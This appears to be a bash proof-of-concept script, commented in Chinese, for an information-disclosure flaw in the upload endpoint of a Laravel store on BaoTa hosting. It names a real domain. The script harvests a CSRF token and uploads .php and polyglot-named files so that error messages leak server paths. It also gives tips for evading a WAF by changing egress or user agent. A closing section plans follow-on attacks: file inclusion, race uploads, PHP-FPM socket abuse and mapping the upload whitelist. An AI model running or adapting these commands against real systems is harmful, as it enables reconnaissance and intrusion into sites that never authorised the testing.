#!/usr/bin/env bash
# =====================================================================
# 上传端点未捕获异常泄露 open_basedir 真实路径（CWE-209）
#   PHP/Laravel + 宝塔主机 + upload_block_queue 上传拦截插件
# 与 kb#855（同站 /ticket_coupon/coupons 视图异常泄 releases/118）为
# 同 webroot 前缀的两条不同泄露通道：本条出自上传面，且额外给出
# /tmp/<内部目录>、/www/server/security/upload_block_queue 与 open_basedir 白名单。
# =====================================================================
# 前置条件
#   1) 一个可自助注册的普通账号及其会话（Laravel：Cookie hc_topup_session / XSRF-TOKEN）
#   2) 该站的上传端点（本例 POST /files，multipart：file=<文件> + type=<业务分类，如 avatar>）
#   3) 站点由宝塔托管且装了 upload_block_queue，且其 open_basedir 不含 /www/server/security
#      —— 于是任何不在上传白名单的后缀都会让插件 is_dir() 抛错
#
# 判据（同时成立才算）
#   a) 白名单后缀（png/jpg）→ 200 + 可回读 URL（正控，证明端点本身正常）
#   b) 同一端点只把 filename 改成 .php → HTTP 500，body 逐字含
#      "open_basedir restriction in effect. File(/www/server/security/upload_block_queue)"
#      与 "allowed path(s): (<真实webroot>:<临时目录>)"
#   c) 换 polyglot 命名重放，响应体逐字一致（非偶发）
#   d) 反证：随机不存在路径 → nginx 404；真实 png → 200（排除 WAF/边缘伪造的 500 假页）
# =====================================================================
set -u
T="${T:-https://<store-host>}"
JAR="${JAR:-cj.txt}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo "== [0] 取 CSRF（Laravel 页面 meta）=="
CSRF=$(curl -sk -b "$JAR" -c "$JAR" -A "$UA" "$T/x_wallet_pay/balance_logs" \
  | grep -o 'name="csrf-token" content="[^"]*"' | sed 's/.*content="//;s/"//')
echo "CSRF len=${#CSRF}"

echo "== [1] 正控：白名单后缀，证明端点正常工作 =="
curl -sk -b "$JAR" -A "$UA" \
  -H "X-CSRF-TOKEN: $CSRF" -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -F "file=@probe.png;filename=probe.png;type=image/png" -F "type=avatar" \
  "$T/files" -w '\nHTTP %{http_code} size=%{size_download}\n'
# 期望：
# HTTP 200 {"status":"success","message":"Uploaded Success",
#           "data":{"url":"https://<host>/upload/avatar/<32hex>.png","value":"upload/avatar/<32hex>.png"}}
# 随后务必回读该 url：200 + image/png，否则上传链路不通，先别下结论

echo "== [2] 漏洞本体：仅改文件名后缀 =="
printf 'PNG' > a.php            # 内容不必是有效 PHP，PNG magic 亦可
curl -sk -b "$JAR" -A "$UA" \
  -H "X-CSRF-TOKEN: $CSRF" -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -F "file=@a.php;filename=a.php;type=image/png" -F "type=avatar" \
  "$T/files" -w '\nHTTP %{http_code} size=%{size_download}\n'
# 期望 HTTP 500（本环境实测 214B）：
# {"code":500,"message":"is_dir(): open_basedir restriction in effect.
#   File(/www/server/security/upload_block_queue) is not within the allowed path(s):
#   (/www/wwwroot/<内部目录>/:/tmp/<内部目录>)"}

echo "== [3] 稳定性：polyglot 命名各重放一发，比对 body =="
cp probe.png poly.php; cp probe.png poly.php.jpg
for f in poly.php poly.php.jpg; do
  curl -sk -b "$JAR" -A "$UA" \
    -H "X-CSRF-TOKEN: $CSRF" -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest' \
    -F "file=@$f;filename=$f;type=image/png" -F "type=avatar" \
    "$T/files" -w '\n[%{http_code} %{size_download}]\n'
done
# 三次 body 逐字相同 → 稳定复现

echo "== [4] 反证：排除边缘/WAF 伪造 =="
curl -sk -A "$UA" "$T/zzz_notexist_9f8e7d"  -o /dev/null -w '404ctl=%{http_code}/%{size_download}\n'
curl -sk -A "$UA" "$T/uploads/<已知真实png>" -o /dev/null -w '200ctl=%{http_code}/%{size_download}\n'

echo "== [5] 同 document root 判定（跨域回读） =="
curl -sk -A "$UA" "https://<同族另一域名>/uploads/<32hex>.png" -o /dev/null \
  -w 'sibling=%{http_code}/%{size_download}/%{content_type}\n'
# 200 + 同一体积 = 两域共用同一 webroot；本例 store.hctopup.com 上传的文件
# 在 store-pro.hctopup.com 上 200/70B/image/png，而同族另三个域名均 404

# ---------------------------------------------------------------------
# 常见失败原因
#   * .php 也 200            → 白名单校验在别处，或插件已修（open_basedir 已含 /www/server/security）
#   * 500 但 message 脱敏    → 框架做了异常脱敏，本结论不成立
#   * 302 到登录页           → 会话失效
#   * 403/413/000            → 边缘或 WAF 先拦：改 --noproxy '*'、降低频率、换出口/UA
# ---------------------------------------------------------------------
# 拿到路径后的用法
#   * 完整 webroot 前缀 + releases/<N> → 找同版本源码/配置、备份与上传目录（与 kb#855 拼起来）
#   * /tmp/<内部目录>  → 临时目录名可喂给 FastCGI/PHP-FPM socket、文件包含、竞争上传等后续链
#   * 宝塔插件自身崩溃点 → 该端点可用于"后缀白名单测绘"：哪个后缀 200（过白名单）、
#     哪个 500（被插件拦），一次列出真实可落盘后缀集合
#   * 同 webroot 多域 → 一个域上传的文件可从另一域回读，跨域复用上传产物